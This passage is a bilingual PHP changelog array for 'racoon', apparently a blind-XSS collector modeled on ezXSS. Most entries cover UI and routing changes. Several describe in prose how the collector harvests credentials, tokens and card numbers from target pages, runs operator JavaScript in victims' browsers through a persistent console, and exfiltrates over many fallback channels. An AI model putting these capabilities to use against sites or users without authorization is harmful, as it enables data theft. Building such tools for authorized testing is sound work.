            'id' => 'Pintu masuk dashboard sekarang mengikuti pola ezXSS: host collector menyajikan JavaScript di root, dan dashboard dibuka lewat /manage. Path /manage dipetakan server ke halaman login, dan pengguna yang sudah masuk diarahkan dari sana ke dashboard. Akses langsung ke /login.php tetap diblokir 404. Dari internet path /manage tetap tidak terjangkau karena ingress tunnel mengunci semua path dashboard, jadi gerbang ini hanya hidup di localhost.',
            'en' => 'The dashboard entry now follows the ezXSS pattern: the collector host serves JavaScript at the root, and the dashboard opens through /manage. The /manage path is mapped by the server to the login page, and signed-in users are redirected from there to the dashboard. Direct /login.php access stays blocked with 404. From the internet the /manage path remains unreachable because the tunnel ingress locks every dashboard path, so this gate only lives on localhost.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'security',
        'title' => [
            'id' => 'Gerbang login dipindah ke path tersamarkan',
            'en' => 'Login gate moved to a disguised path',
        ],
        'body' => [
            'id' => 'Halaman login tidak lagi bisa dibuka langsung lewat /login.php. Login sekarang hidup di path tersamarkan yang didefinisikan konstanta RAC_LOGIN_PATH di config.php dan dipetakan server Apache ke login.php, dan akses langsung ke /login.php membalas 404 termasuk dari localhost. Semua redirect yang mengarah ke login mengikuti path tersamarkan itu. Dari internet path tersamarkan itu tetap tidak terjangkau karena ingress tunnel hanya melayani collector dan callback.',
            'en' => 'The login page can no longer be opened directly through /login.php. Login now lives at a disguised path defined by the RAC_LOGIN_PATH constant in config.php and mapped by the Apache server to login.php, and direct /login.php access returns 404 including from localhost. Every redirect that points at login now follows that disguised path. From the internet the disguised path stays unreachable because the tunnel ingress only serves the collector and callbacks.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'collector',
        'title' => [
            'id' => 'Header payload hasil build memakai identitas racoon5',
            'en' => 'Built payload header now carries the racoon5 identity',
        ],
        'body' => [
            'id' => 'Baris pertama file payload hasil build sekarang berbunyi racoon5 dan github.com/evlskyy/racoon5 seperti header payload ezXSS, diikuti baris Built by sky yang menandai file ini hasil generate script build. Perubahan ini hanya pada komentar kepala file sehingga payload tetap berjalan sama persis.',
            'en' => 'The first lines of the built payload file now read racoon5 and github.com/evlskyy/racoon5 like a ezXSS payload header, followed by the Built by sky line marking this file as buildscript output. This only changes the file header comment, so the payload executes exactly as before.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'collector',
        'title' => [
            'id' => 'jsContext securityScan mengikuti analyzeJavaScriptContext ezXSS',
            'en' => 'securityScan jsContext now follows ezXSS analyzeJavaScriptContext',
        ],
        'body' => [
            'id' => 'Bagian jsContext pada securityScan collector sekarang terdiri dari tiga bagian seperti analyzeJavaScriptContext ezXSS: frameworks yang terdeteksi di window (jQuery termasuk alias $, Angular, React, Vue), globalVariables yang hanya berisi nama mencurigakan menurut pola password, token, key, secret, api, auth, session, dan admin, serta exposedAPIs yang memeriksa fetch, XMLHttpRequest, WebSocket, postMessage, localStorage, dan sessionStorage. Enumurasi global mentah tiga ratus nama yang lama digantikan bentuk tersaring ini, dan kegagalan saat pemeriksaan dicatat sebagai field error tanpa membatalkan scan.',
            'en' => 'The jsContext part of the collector securityScan now has three parts like the ezXSS analyzeJavaScriptContext: detected frameworks on window (jQuery including the $ alias, Angular, React, Vue), globalVariables holding only suspicious names matching the password, token, key, secret, api, auth, session, and admin pattern, and exposedAPIs checking fetch, XMLHttpRequest, WebSocket, postMessage, localStorage, and sessionStorage. The old raw enumeration of three hundred global names was replaced by this filtered shape, and failures during inspection are recorded as an error field without aborting the scan.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'collector',
        'title' => [
            'id' => 'Security Scanner memindai data sensitif seperti ezXSS',
            'en' => 'Security Scanner now scans sensitive data like ezXSS',
        ],
        'body' => [
            'id' => 'Bagian sensitiveData pada securityScan collector sekarang memindai teks body halaman dengan pola email, kartu kredit, password, api_key, dan secret, lalu berjalan menyusuri komentar DOM untuk pola yang sama beserta snippet seratus karakter pertamanya, persis detectSensitiveData ezXSS. Sebelumnya racoon hanya menghitung input form bertipe email dan komentar selalu kosong. Hasilnya tetap disimpan di bawah securityScan.sensitiveData pada field extra laporan.',
            'en' => 'The sensitiveData part of the collector securityScan now scans the page body text with the email, credit card, password, api_key, and secret patterns, then walks DOM comments for the same patterns with a hundred character snippet, exactly like the ezXSS detectSensitiveData. Previously racoon only counted email form inputs and comments were always empty. The result still lands under securityScan.sensitiveData in the report extra field.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'lane',
        'title' => [
            'id' => 'Tunnel publik dikunci: dashboard hanya dari localhost',
            'en' => 'Public tunnel locked down: dashboard is localhost only',
        ],
        'body' => [
            'id' => 'Ingress tunnel racoon dikunci remote atas izin pemilik. Dari internet sekarang hanya root collector, /p.php, /beacon.php, dan library screenshot html2canvas yang terlayani. Semua path dashboard di host racoon dan seluruh host konsol waf membalas 404 di edge Cloudflare, sehingga tidak ada permukaan login publik menuju operasi laptop lokal. Dashboard dan konsol WAF tetap hidup penuh lewat http://127.0.0.1:8099. Cloudflare Access belum diaktifkan pada akun ini sehingga tidak bisa dipasang lewat API token yang ada; setelah Zero Trust diaktifkan sekali dari dashboard Cloudflare, Access bisa dipasang dari sini untuk membuka dashboard terproteksi secara remote.',
            'en' => 'The racoon tunnel ingress was locked down remotely with the owner permission. From the internet only the root collector, /p.php, /beacon.php, and the html2canvas screenshot library are served now. Every dashboard path on the racoon host and the entire waf console host return 404 at the Cloudflare edge, so no public login surface reaches the local laptop operation. The dashboard and WAF console keep working fully over http://127.0.0.1:8099. Cloudflare Access is not enabled on this account yet so it cannot be provisioned through the existing API token; once Zero Trust is enabled once from the Cloudflare dashboard, Access can be provisioned from here to reopen a protected remote dashboard.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'lane',
        'title' => [
            'id' => 'Root host collector menyajikan JS seperti ezXSS, dashboard pindah ke /dashboard',
            'en' => 'Collector host root now serves JS like ezXSS, dashboard lives at /dashboard',
        ],
        'body' => [
            'id' => 'Membuka https://racoon.domainkamu.com sekarang membalas collector JavaScript payload default (200 application/javascript), persis perilaku root https://xss.domainkamu.com pada ezXSS, bukan lagi halaman login. Dashboard blind berpintu di /dashboard dan login tetap bekerja dari sana maupun /login.php lama. Di localhost perilaku lama tidak berubah. Fallback host pada template snippet juga diganti ke racoon.domainkamu.com untuk persiapan cloning publik, sementara host snippet instalasi ini tetap berasal dari APP_URL mesin masing masing.',
            'en' => 'Opening https://racoon.domainkamu.com now returns the default payload JavaScript collector (200 application/javascript), exactly like the ezXSS https://xss.domainkamu.com root behaves, instead of the login page. The blind dashboard door is now /dashboard and login keeps working from there and from the old /login.php. Localhost behavior is unchanged. Snippet template host fallbacks also switched to racoon.domainkamu.com for the public clone preparation, while each installation snippet host still comes from its own APP_URL setting.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Baris toggle payload diluruskan mengikuti ezXSS',
            'en' => 'Payload toggle rows straightened out following ezXSS',
        ],
        'body' => [
            'id' => 'Baris toggle pada panel Yang dikumpulkan, Perilaku, dan Extensions sebelumnya tampil teks di atas dan switch di bawah di tengah karena aturan label form global memaksakan arah kolom. Arah baris toggle sekarang dikunci khusus untuk form payload sehingga label selalu di kiri dan switch di kanan dalam satu baris seperti ezXSS, dengan padding panel dan jarak antar panel yang sedikit dilonggarkan. Hanya CSS yang berubah, tidak ada kode fungsi yang disentuh.',
            'en' => 'Toggle rows in the Collect, Behaviour, and Extensions panels previously rendered with the label on top and the switch centered below because a global form label rule forced the column direction. The toggle row direction is now locked for the payload form so the label always sits left and the switch right on one line like ezXSS, with slightly loosened panel padding and panel gaps. Only CSS changed, no functional code was touched.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'collector',
        'title' => [
            'id' => 'Panel Extensions memecah toggle Fingerprint/extra seperti ezXSS',
            'en' => 'Extensions panel splits the Fingerprint/extra toggle like ezXSS',
        ],
        'body' => [
            'id' => 'Toggle koleksi Fingerprint/extra yang menyatu digantikan panel Extensions tersendiri di form payload dengan tiga switch seperti detail payload ezXSS: Enhanced Platform Info, Platform Info, dan Security Scanner, masing-masing versi 2.0 dengan deskripsi singkatnya. Collector sekarang menjalankan hanya extension yang dipilih payload tersebut dan menyimpannya di bawah kunci platformInfo, enhanced, dan securityScan pada data extra, sementara payload lama tanpa field extensions mewarisi perilaku lama yaitu ketiganya aktif. Toggle koleksi extra di server diturunkan otomatis dari pilihan extension.',
            'en' => 'The combined Fingerprint/extra collection toggle was replaced by a dedicated Extensions panel in the payload form with three switches like the ezXSS payload detail: Enhanced Platform Info, Platform Info, and Security Scanner, each version 2.0 with its short description. The collector now runs only the extensions selected for that payload and stores them under the platformInfo, enhanced, and securityScan keys of the extra data, while older payloads without an extensions field inherit the previous behavior with all three active. The server side extra collection toggle is derived automatically from the extension choices.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'collector',
        'title' => [
            'id' => 'Persistent console sungguhan lewat long-poll per sesi',
            'en' => 'Real persistent console over per-session long polling',
        ],
        'body' => [
            'id' => 'Mode persisten sekarang membuka channel konsol sungguhan seperti ezXSS. Collector dengan payload persisten melakukan long-poll ke beacon.php memakai rac_bid sesinya, dan server menahan request sampai dua puluh detik menunggu perintah dari antrian sesi. Di halaman detail Sesi, pemilik payload atau admin bisa mengirim potongan JavaScript dari kotak Konsol sesi yang berjalan di konteks halaman target, dan hasil eval-nya kembali sebagai log konsol dengan indikator Live. Pengiriman perintah hanya untuk pemilik atau admin, dan antrian sesi tersimpan per bid di data lokal.',
            'en' => 'Persistent mode now opens a real console channel like ezXSS. A collector with a persistent payload long-polls beacon.php using its rac_bid session, and the server holds the request for up to twenty seconds waiting for queued commands. On the session detail page, the payload owner or an admin can send a JavaScript snippet from the Session console box, which runs in the target page context, and its eval result comes back as a console log with a Live indicator. Command pushing is restricted to the owner or an admin, and session queues are stored per bid in local data.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'collector',
        'title' => [
            'id' => 'Collector rac_* ditambah bypass multi-kanal dan attach overflow',
            'en' => 'rac_* collector gained multi-channel bypass and attach overflow',
        ],
        'body' => [
            'id' => 'Collector racoon sekarang menyertakan injeksi protokol per payload (rac_bb, batas attach rac_mb, dan daftar tidak dikumpulkan rac_nc), id sesi rac_bid per halaman, dan field bid pada laporan. Bila callback utama gagal, collector mencoba sekali lagi dengan field berat dikosongkan, lalu menyalakan bypass multi-kanal rac_bc yang menembak semua kanal probe (img, connect, css, font, script, media, frame, object, prefetch, preload, eventsource, form, manifest, report) dengan sinyal base64url terpotong seperti ez_bc. Bila DOM dan screenshot gabungannya melewati batas attach, keduanya diunggah terpisah lewat rac_atp dengan token rac_at dan dijahit server ke laporan yang sama, menerima juga nama field lama ez_at dan ez_bid selama masa transisi.',
            'en' => 'The racoon collector now includes per payload protocol injection (rac_bb, the rac_mb attach limit, and the rac_nc not-collected list), a per page rac_bid session id, and a bid field on reports. When the main callback fails, the collector retries once with heavy fields stripped, then fires the multi-channel rac_bc bypass across every probe channel (img, connect, css, font, script, media, frame, object, prefetch, preload, eventsource, form, manifest, report) with the trimmed base64url signal like ez_bc. When combined DOM and screenshot exceed the attach limit, both upload separately through rac_atp under a rac_at token and are stitched by the server into the same report, accepting the legacy ez_at and ez_bid field names during transition.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'collector',
        'title' => [
            'id' => 'Collector dipindah ke sumber rac_* terbaca dengan build dan shim ez_*',
            'en' => 'Collector moved to readable rac_* source with build and ez_* shim',
        ],
        'body' => [
            'id' => 'Payload default racoon sekarang dibangun dari satu sumber terbaca collector/rac-collector.src.js memakai namespace rac_ sebagai nama kanonik, lengkap dengan helper rac_n, rac_has, dan rac_a untuk mendaftarkan data extra dari custom JS. Script ops/build-collector.php menggabungkannya menjadi assets/collector-built.js, dan p.php menyajikannya dengan placeholder per payload yang diganti saat runtime. Di akhir blok helper dipasang shim kompatibilitas yang mengekspos fungsi yang sama sebagai window.ez_n, window.ez_has, dan window.ez_a, sehingga custom JS dan extension gaya ezXSS tetap bekerja di atas collector racoon. Regresi collector penuh tetap lulus 20 dari 20.',
            'en' => 'The default racoon payload is now built from one readable source, collector/rac-collector.src.js, using the rac_* namespace as canonical, complete with rac_n and rac_has helpers and rac_a for registering extra data from custom JS. The ops/build-collector.php script bundles it into assets/collector-built.js, and p.php serves it with per payload placeholders replaced at runtime. A compatibility shim at the end of the helper block exposes the same functions as window.ez_n, window.ez_has, and window.ez_a, so ezXSS style custom JS and extensions keep working on top of the racoon collector. The full collector regression still passes 20 of 20.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'url',
        'title' => [
            'id' => 'Aset layout dibuat absolut agar URL cantik dalam tidak pecah',
            'en' => 'Layout assets made absolute so deep clean URLs do not break',
        ],
        'body' => [
            'id' => 'Halaman detail payload pada URL cantik /payloads/<slug> sempat tampil tanpa CSS karena semua path aset di layout bersifat relatif dan ter-resolve ke /payloads/assets/ yang tidak ada. Seluruh aset layout sekarang absolut dari root: stylesheet, favicon, manifest, logo brand, ikon judul, script footer, dan avatar, termasuk tautan profil dan form logout di layout. Form simpan pada URL cantik terverifikasi bekerja end-to-end.',
            'en' => 'The payload detail page on the clean /payloads/<slug> URL briefly rendered without CSS because every asset path in the layout was relative and resolved to a nonexistent /payloads/assets/ location. Every layout asset is now absolute from the root: stylesheets, favicons, manifest, brand logo, title icon, footer scripts, and avatars, including the profile dropdown links and logout form. Saving the form from the clean URL is verified working end to end.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'url',
        'title' => [
            'id' => 'URL halaman bersih tanpa .php seperti ezXSS',
            'en' => 'Clean page URLs without .php like ezXSS',
        ],
        'body' => [
            'id' => 'Halaman utama racoon sekarang memakai URL cantik tanpa ekstensi .php: /dashboard, /payloads, /payloads/<slug>, /reports, /reports/<nomor>, dan /sessions, mengikuti pola /manage/... di ezXSS. Semua tautan navigasi utama, baris payload, dan redirect pasca simpan memakai URL cantik ini, dan host waf diarahkan balik ke host racoon untuk path path tersebut. URL .php lama tetap bekerja karena rewrite yang sama memetakannya ke file yang sama. Toolbar halaman Laporan juga diselaraskan menjadi satu baris berisi tab Kotak masuk atau Diarsipkan, dropdown payload, dan pencarian lebar, dengan tabel rata tanpa bantalan kartu.',
            'en' => 'The main racoon pages now use clean URLs without the .php extension: /dashboard, /payloads, /payloads/<slug>, /reports, /reports/<number>, and /sessions, following the ezXSS /manage/... pattern. Every main navigation link, payload row, and post-save redirect uses these clean URLs, and the waf host redirects back to the racoon host for those paths. Old .php URLs keep working because the same rewrites map them to the same files. The Reports page toolbar was also aligned into a single row holding the Inbox or Archived tabs, the payload dropdown, and a wide search field, with the table flush and without card padding.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'builder',
        'title' => [
            'id' => 'Modal Auto-pick menampilkan vonis analisis CSP secara langsung',
            'en' => 'Auto-pick modal shows the CSP analysis verdict live',
        ],
        'body' => [
            'id' => 'Modal Auto-pick di builder sekarang menampilkan panel vonis langsung di bawah kolom CSP begitu CSP ditempel atau diketik, sama seperti ezXSS. Panelnya menunjukkan vonis Script bisa jalan, Hanya script inline, atau Script terblokir beserta alasannya, lalu baris Catatan per direktif seperti object-src yang tidak dibatasi, form-action yang tidak diset, dan report-only yang hanya mencatat. Tombol Buka vektor tetap menerapkan pilihan yang sama ke builder.',
            'en' => 'The builder Auto-pick modal now shows a verdict panel directly under the CSP field as soon as a CSP is pasted or typed, just like ezXSS. The panel shows a Script runs, Inline script only, or Script blocked verdict with its reason, followed by per directive Note rows such as unrestricted object-src, unset form-action, and a logging only report-only policy. The Open vector button still applies the same choice to the builder.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Akar modal menempel di kiri pada tema ezXSS.ui diperbaiki',
            'en' => 'Root cause of modals sticking left under ezXSS.ui fixed',
        ],
        'body' => [
            'id' => 'Modal Buat payload sebelumnya tetap menempel di tepi kiri layar pada tema ezXSS.ui. Penyebab akarnya stylesheet tema ezXSS.ui mendefinisikan kelas modal sebagai kotak selebar 480px itu sendiri, sehingga wadah modal ikut menyusut menjadi 480px dan menempel di kiri meski aturan penengahannya sudah ada. Lebar wadah modal sekarang dikunci penuh memakai aturan ber-ID sehingga tetap tepat di tengah pada semua tema, termasuk modal Auto-pick.',
            'en' => 'The Create payload modal previously stayed stuck to the left edge under the ezXSS.ui theme. The root cause is that the ezXSS.ui theme stylesheet defines the modal class as the 480px wide box itself, so the modal container shrank to 480px and stuck left despite the centering rules. The modal container width is now locked full width with ID scoped rules, keeping it exactly centered under every theme, including the Auto-pick modal.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Modal payload kembali ke tengah di tema ezXSS.ui',
            'en' => 'Payload modals centered again under the ezXSS.ui theme',
        ],
        'body' => [
            'id' => 'Modal Buat payload, Kelola akses, Transfer, dan Hapus sebelumnya menempel di kiri layar pada tema ezXSS.ui karena stylesheet tema dimuat sesudah builder dan menimpa aturan penengahan. Penengahan modal sekarang dikunci memakai margin auto pada kotak modal dan aturan ber-ID sehingga menang di semua tema dan modal selalu tepat di tengah layar.',
            'en' => 'The Create payload, Manage access, Transfer, and Delete modals previously stuck to the left edge under the ezXSS.ui theme because the theme stylesheet loads after the builder sheet and overrode the centering rules. Modal centering is now locked in with auto margins on the modal box and ID scoped rules so it wins under every theme and the modal always sits in the exact center of the screen.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Kontrol instance Alur sejajar dengan tab Alur dan Aturan',
            'en' => 'Flows instance controls aligned with the Flows and Rules tabs',
        ],
        'body' => [
            'id' => 'Baris kontrol Online, Instance, Kembali ke Proxy, dan Perbarui yang sebelumnya berada di barisnya sendiri dipindahkan naik sejajar dengan tab Alur dan Aturan pada satu baris yang sama. Tab berada di kiri dan kontrol instance di kanan dalam satu baris tab yang memakai garis bawah yang sama.',
            'en' => 'The Online, Instance, Back to Proxy, and Refresh controls row that previously sat on its own line was moved up onto the same row as the Flows and Rules tabs. The tabs sit on the left and the instance controls on the right inside one tab bar sharing the same bottom border.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'report',
        'title' => [
            'id' => 'Tombol Sebelumnya dan Berikutnya di detail report dihapus',
            'en' => 'Previous and Next buttons removed from the report detail',
        ],
        'body' => [
            'id' => 'Tombol Sebelumnya dan Berikutnya pada baris atas halaman detail report dihapus. Pil posisi Report #nomor dari total tetap tampil di tengah sebagai penanda posisi, mengikuti detail report ezXSS yang hanya memakai tombol kembali.',
            'en' => 'The Previous and Next buttons on the report detail top row were removed. The Report #number of total position pill stays centered as the position marker, following the ezXSS report detail which only carries a back button.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Jarak kosong di halaman Alur dirapatkan',
            'en' => 'Excessive gap on the Flows page tightened',
        ],
        'body' => [
            'id' => 'Ruang kosong berlebihan antara baris judul halaman dan baris kontrol instance di halaman Alur dirapatkan. Padding atas wadah Alur dihapus dan margin bawah pagehead dikunci 12px untuk semua tema, sehingga baris Online dan Instance langsung mengikuti pill navigasi tanpa celah lebar.',
            'en' => 'The excessive empty space between the page title row and the instance controls row on the Flows page was tightened. The Flows container top padding was removed and the pagehead bottom margin is now locked at 12px for every theme, so the Online and Instance row follows the navigation pills directly without a wide gap.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Logo skyProxy ganda di halaman Proxy dihapus',
            'en' => 'Duplicated skyProxy logo on the Proxy page removed',
        ],
        'body' => [
            'id' => 'Logo skyProxy besar di kepala isi halaman Proxy dicabut karena ikon skyProxy pada judul halaman sudah menempati posisi yang sama. Subjudul panel proxy dan kontrol instance tetap seperti semula.',
            'en' => 'The large skyProxy logo in the Proxy page content header was removed because the skyProxy icon in the page title already occupies that spot. The proxy panel subtitle and instance controls stay as they were.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Tabel Alur dan Aturan disejajarkan dengan logo dan diperlebar',
            'en' => 'Flows and rules tables aligned with the logo and widened',
        ],
        'body' => [
            'id' => 'Wadah Alur sebelumnya memakai padding horizontal sendiri sehingga tabelnya masuk ke dalam dari tepi logo racoon. Padding horizontal wadah Alur dihapus agar tepi kiri dan kanan tabel sejajar dengan logo dan judul halaman, dan lebar kontainer utama dinaikkan dari 1180px menjadi 1240px supaya tabelnya sedikit lebih luas di semua halaman.',
            'en' => 'The Flows container previously had its own horizontal padding, so its table sat inset from the racoon logo edge. The Flows container horizontal padding was removed so the table edges line up with the logo and page title, and the main container width was raised from 1180px to 1240px so the table sits a little wider on every page.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Subjudul daftar di halaman Alur dihapus',
            'en' => 'List subtitle removed from the Flows page',
        ],
        'body' => [
            'id' => 'Baris subjudul daftar, detail, replay/mock/block. di kepala halaman Alur dihapus. Baris kontrol instance di kanannya tetap pada posisi kanan melalui margin auto agar tataletaknya menyesuaikan tanpa teks tersebut.',
            'en' => 'The list subtitle line in the Flows page header was removed. Its instance controls row now stays on the right through an auto margin so the layout adjusts cleanly without that text.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Ikon skyProxy pada judul diperbesar dan sebaris dengan ALUR',
            'en' => 'skyProxy icon in the title enlarged and kept on the ALUR line',
        ],
        'body' => [
            'id' => 'Ikon skyProxy pada judul halaman Alur diperbesar hingga setara logo aslinya dan judul dibuat satu baris agar ikon tidak turun ke baris kedua saat nav pill mengambil tempat. Judul sekarang terbaca ALUR skyProxy dalam satu baris dengan ikon berukuran besar.',
            'en' => 'The skyProxy icon in the Flows page title was enlarged to match the original logo size and the title now stays on one line so the icon no longer drops to a second row when the pill nav takes space. The title now reads ALUR skyProxy on a single line with a large icon.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Logo skyProxy di halaman Alur naik ke judul halaman',
            'en' => 'The skyProxy logo on the Flows page moved up into the page title',
        ],
        'body' => [
            'id' => 'Logo skyProxy besar yang sebelumnya berada di kepala isi halaman Alur dipindahkan naik ke baris judul halaman, menggantikan posisi teks SkyProxy pada judul. Logo di badan halaman dan judul sr-only lama yang menduplikasi judul dicabut, menyisakan satu logo skyProxy saja di halaman Alur, yaitu ikon pada judul ALUR skyProxy.',
            'en' => 'The large skyProxy logo that used to sit in the Flows page content header moved up into the page title row, taking the place the SkyProxy text had. The logo in the page body and the old sr-only heading duplicating the title were removed, leaving a single skyProxy logo on the Flows page, the icon inside the ALUR skyProxy title.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Teks SkyProxy pada judul Alur diganti ikon skyProxy',
            'en' => 'SkyProxy text in the Flows title replaced by the skyProxy icon',
        ],
        'body' => [
            'id' => 'Kata SkyProxy pada judul halaman Alur tidak lagi ditulis sebagai teks. Judulnya sekarang menampilkan ikon wordmark skyProxy di tempat kata itu berada, memakai aset skyproxy-logo.png yang sama dengan kepala halaman Alur. Penggantian terjadi di perender judul global sehingga berlaku di judul bahasa Indonesia maupun Inggris.',
            'en' => 'The word SkyProxy in the Flows page title is no longer written as text. The title now shows the skyProxy wordmark icon in its place, using the same skyproxy-logo.png asset as the Flows page header. The replacement happens in the global title renderer, so it applies to both the Indonesian and English titles.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'payload',
        'title' => [
            'id' => 'Alur payload mengikuti ezXSS: modal buat, Access, Transfer, dan Delete',
            'en' => 'Payload flow now follows ezXSS: create modal, Access, Transfer, and Delete',
        ],
        'body' => [
            'id' => 'Halaman Payload sekarang hanya berisi daftar dan toolbar pencarian, filter Semua pengguna, serta tombol Buat payload, sama seperti ezXSS. Tombol Buat payload membuka modal dengan pilihan Pemilik dan kolom Domain atau domain/path, lalu langsung membuka halaman detail payload baru untuk diatur koleksi dan perilakunya. Di halaman detail, tombol Access membuka modal Kelola akses untuk menambah pengguna dengan level View atau Edit beserta daftar akses yang ada, tombol Transfer membuka modal alih kepemilikan ke pengguna lain, dan tombol Delete membuka modal konfirmasi merah. Ketiganya bekerja sungguhan di server dengan pemeriksaan level akses owner, edit, dan view pada daftar, simpan, transfer, akses, dan hapus. Builder dan form pengaturan hanya tampil di halaman detail.',
            'en' => 'The Payloads page now holds only the list and its toolbar with search, an All users filter, and the Create payload button, just like ezXSS. The Create payload button opens a modal with an Owner select and a Domain or domain/path field, then lands straight on the new payload detail page for configuring collection and behaviour. On the detail page, Access opens a Manage access modal for adding users at View or Edit level with the existing access list, Transfer opens an ownership transfer modal, and Delete opens a red confirmation modal. All three work for real on the server with owner, edit, and view access level checks across listing, saving, transfer, access, and deletion. The builder and settings form now appear only on the detail page.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Dasbor bersih, Recent Reports pindah ke halaman Laporan',
            'en' => 'Clean dashboard, Recent Reports moved to the Reports page',
        ],
        'body' => [
            'id' => 'Tabel Recent Reports dicabut dari Dasbor supaya halaman utamanya bersih berisi kartu statistik dan panel Most common saja. Halaman Laporan di reports.php ditata mengikuti ezXSS: tab Kotak masuk dan Diarsipkan, dropdown payload, pencarian, tabel URL dua baris dengan Payload, IP, Browser, dan Waktu, checkbox dengan aksi arsip dan hapus massal, serta klik baris membuka detail report. Detail report dibuka dengan judul REPORT bernomor, tombol Delete, Archive, dan Share, kartu Information berisi baris field dengan tombol salin, lalu kartu berbagi di bawahnya.',
            'en' => 'The Recent Reports table was removed from the Dashboard so the main page stays clean with only the stat cards and Most common panels. The Reports page at reports.php now follows ezXSS: Inbox and Archived tabs, a payload dropdown, search, a URL two line table with Payload, IP, Browser, and Time columns, checkboxes with bulk archive and delete actions, and row clicks that open the report detail. The report detail opens with a numbered REPORT title, Delete, Archive, and Share buttons, an Information card of field rows with copy buttons, and the share card below it.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'payload',
        'title' => [
            'id' => 'Klik payload membuka halaman detail seperti ezXSS',
            'en' => 'Clicking a payload opens a detail page like ezXSS',
        ],
        'body' => [
            'id' => 'Nama payload di tabel daftar sekarang membuka halaman detail payload pada payloads.php?payload=<slug>. Halaman detail menampilkan judul Payload dan nama payload, tautan balik Semua payload, tombol Akses untuk menyalin snippet dan Hapus, builder yang terarah memakai slug payload tersebut, dan form pengaturan terisi nilai tersimpan: Yang dikumpulkan, Perilaku, Ekstrak halaman tambahan, Filter izinkan atau tolak, serta Custom JS sebelum dan setelah kirim. Tombol Simpan perubahan memperbarui payload lewat handler update baru yang divalidasi sama seperti pembuatan payload.',
            'en' => 'The payload name in the list table now opens a payload detail page at payloads.php?payload=<slug>. The detail page shows a Payload title with the payload name, an All payloads back link, Access and Delete buttons, the builder scoped to that payload slug, and a settings form prefilled from the stored values: Collect, Behaviour, Extract extra pages, Allow or deny filters, and Custom JS before and after send. The Save changes button updates the payload through a new update handler validated exactly like payload creation.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Label metrik Most common: Asal menjadi Domain',
            'en' => 'Most common metric label: Asal renamed to Domain',
        ],
        'body' => [
            'id' => 'Opsi metrik pertama pada panel Paling sering muncul di Dasbor diganti namanya dari Asal menjadi Domain, mengikuti kolom Domain yang dipakai di tabel laporan.',
            'en' => 'The first metric option on the Dasbor Most common panels was renamed from Asal to Domain, matching the Domain column used in the report tables.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Pill navigasi diseragamkan mengikuti spesifikasi ezXSS',
            'en' => 'Navigation pills unified following the ezXSS specification',
        ],
        'body' => [
            'id' => 'Item nav utama dan tombol grup Pantau serta Lab sekarang memakai satu spesifikasi pill yang sama persis dengan topnav ezXSS hasil crawl: padding 8 kali 15, ikon 16px dengan jarak 7px, font medium yang berubah menjadi semibold saat aktif, hover yang hanya mengubah warna teks, transisi 180ms, dan pill aktif solid memakai warna aksen tema. Nav juga tidak bisa lagi terseleksi teksnya sehingga tidak ada lagi blok biru berantakan saat klik atau drag.',
            'en' => 'The main nav items and the Pantau and Lab group buttons now share one pill specification taken exactly from the crawled ezXSS topnav: 8 by 15 padding, 16px icons with a 7px gap, medium font turning semibold when active, hover that only changes text color, a 180ms transition, and a solid accent pill for the active page in the theme accent color. The nav can no longer be text selected, so messy blue selection blocks no longer appear on click or drag.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Anatomi halaman mengikuti ezXSS 5.0: pagehead, Overview, dan halaman Laporan',
            'en' => 'Page anatomy now follows ezXSS 5.0: pagehead, Overview, and a Reports page',
        ],
        'body' => [
            'id' => 'Hasil crawl dashboard ezXSS lokal dipindahkan ke racoon secara sistematis. Header menjadi satu baris seperti ezXSS, dan setiap halaman membuka dengan pagehead berisi judul halaman uppercase di kiri dan nav pill rata kanan sebaris, memakai judul yang selama ini dikirim tiap halaman ke layout sehingga h1 duplikat di halaman halaman dihapus. Overview dirombak menjadi dua kartu statistik (Laporan dengan chip tujuh hari, dan Sesi berisi klien dan request) ditambah tiga panel Paling sering muncul untuk Asal, Alamat IP, dan Payload dengan pemilih metrik yang berfungsi. Halaman Laporan baru tersedia di reports.php dengan pencarian, filter payload, tabel bernomor urut, dan paging, dan pill Laporan ditambahkan ke navigasi utama. Fungsinya tetap fungsi racoon sendiri, strukturnya yang mengikuti ezXSS.',
